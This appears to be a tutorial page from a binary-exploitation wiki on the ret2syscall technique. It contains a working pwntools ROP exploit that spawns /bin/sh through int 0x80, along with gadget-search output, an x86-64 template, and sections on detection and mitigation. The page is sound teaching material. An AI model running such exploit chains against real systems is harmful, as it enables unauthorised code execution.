# ret2syscall

> Build a ROP chain that loads the `execve("/bin/sh", NULL, NULL)` arguments into registers and traps directly into the kernel via `int 0x80` / `syscall`, never touching libc.

## Mechanism

!!! note "Why it works"
    A `ret2libc` chain depends on libc being mapped and its symbols
    locatable. But the kernel exposes an even more fundamental interface:
    the **system-call ABI**. On Linux/x86 the user program requests a
    service by loading the syscall number and arguments into a fixed set
    of registers and executing a trap instruction — `int 0x80` on 32-bit,
    `syscall` on x86-64. The kernel does not care *who* set up those
    registers or *how* control reached the trap.

    The invariant: **the syscall ABI is a register contract, and ROP can
    satisfy any register contract.** If the binary (statically linked, or
    just large) contains `pop`-gadgets for each argument register plus a
    trap instruction somewhere in its `r-x` pages, an attacker can forge a
    complete `execve` call out of borrowed instruction fragments. No libc
    symbol, no leaked address, no injected code — only the constant
    register/number convention the kernel itself defines.

    The 32-bit `execve` contract is `eax=11 (0xb)`, `ebx=&"/bin/sh"`,
    `ecx=0`, `edx=0`, then `int 0x80`. On x86-64 it is `rax=59`,
    `rdi=&"/bin/sh"`, `rsi=0`, `rdx=0`, then `syscall`.

## Walkthrough

!!! warning "Lab only"
    Use a binary you own. This technique shines against **statically
    linked, NX-enabled, no-PIE** binaries where there is no libc to return
    to but the binary itself is full of gadgets.

**1. Triage.** A static binary has no PLT but plenty of gadgets:

```text
$ checksec --file=./rop
Arch:     i386-32-little
RELRO:    Partial RELRO
NX:       NX enabled
PIE:      No PIE
$ file ./rop
./rop: ELF 32-bit LSB executable, ... statically linked, not stripped
```

**2. Find the four building blocks** with ROPgadget. We need to set
`eax`, the trio `edx/ecx/ebx`, the `int 0x80` trap, and a `/bin/sh`
string:

```text
$ ROPgadget --binary rop --only 'pop|ret' | grep 'eax'
0x080bb196 : pop eax ; ret
$ ROPgadget --binary rop --only 'pop|ret' | grep -E 'edx.*ecx.*ebx'
0x0806eb90 : pop edx ; pop ecx ; pop ebx ; ret
$ ROPgadget --binary rop --only 'int'
0x08049421 : int 0x80
$ ROPgadget --binary rop --string '/bin/sh'
0x080be408 : /bin/sh
```

**3. Confirm the overflow offset** (e.g. with a cyclic pattern in gdb):

```text
(gdb) run $(cyclic 200)
... SIGSEGV ...
(gdb) print $eip       # = 0x6161616c
(gdb) print cyclic_find(0x6161616c)
offset = 112
```

**4. Assemble the chain.** Order matters: load `eax`, then the
`edx/ecx/ebx` trio in one gadget, then trap.

```python
from pwn import *

elf  = ELF('./rop')
p    = process('./rop')

pop_eax         = 0x080bb196   # pop eax ; ret
pop_edx_ecx_ebx = 0x0806eb90   # pop edx ; pop ecx ; pop ebx ; ret
int_0x80        = 0x08049421   # int 0x80
binsh           = 0x080be408   # "/bin/sh"

payload  = b'A' * 112
payload += flat(
    pop_eax,         0xb,       # eax = 11 (execve)
    pop_edx_ecx_ebx, 0, 0, binsh,  # edx=0, ecx=0, ebx=&"/bin/sh"
    int_0x80,                   # trap into kernel
)

p.sendline(payload)
p.interactive()                 # => $ shell
```

??? example "x86-64 variant (rax=59, syscall)"
    ```python
    pop_rax = 0x...    # pop rax ; ret
    pop_rdi = 0x...    # pop rdi ; ret
    pop_rsi = 0x...    # pop rsi ; ret
    pop_rdx = 0x...    # pop rdx ; ret
    syscall = 0x...    # syscall ; ret   (or "syscall")
    binsh   = 0x...    # "/bin/sh"

    payload  = b'A' * offset
    payload += flat(
        pop_rdi, binsh,   # arg1 = "/bin/sh"
        pop_rsi, 0,       # arg2 = NULL
        pop_rdx, 0,       # arg3 = NULL
        pop_rax, 59,      # execve
        syscall,
    )
    ```
    Find gadgets with `ROPgadget --binary vuln | grep 'pop rax'` and
    `grep 'syscall'`. If the trio gadgets are scarce, see
    [ret2csu](ret2csu.md) for populating `rdx`/`rsi` via
    `__libc_csu_init`.

## Detection

- A `ret` landing on a `pop reg; ... ; int 0x80` sequence inside data the
  attacker controls is the signature; the stack/return address points
  into the middle of functions rather than at function entries.
- `seccomp-bpf` filters that whitelist syscalls neutralize the *useful*
  syscalls (e.g. block `execve`) even if the chain executes.
- CFI / shadow stacks ([Intel CET](../mitigation/intel-cet-shadow-stack.md))
  detect the corrupted return addresses that bootstrap the chain.

## Mitigation

- A hardware shadow stack
  ([Intel CET](../mitigation/intel-cet-shadow-stack.md)) makes the initial
  return-address overwrite fatal before any gadget runs.
- `seccomp` syscall filtering blocks the syscall the chain ultimately
  wants to issue.
- The root cause is the memory-safety bug that grants stack control; see
  [stack-buffer-overflow](stack-buffer-overflow.md).

## References

- [CTF Wiki — Basic ROP / ret2syscall](https://ctf-wiki.mahaloz.re/pwn/linux/stackoverflow/basic-rop/)
- [CTF 101 — Return Oriented Programming](https://ctf101.org/binary-exploitation/return-oriented-programming/)
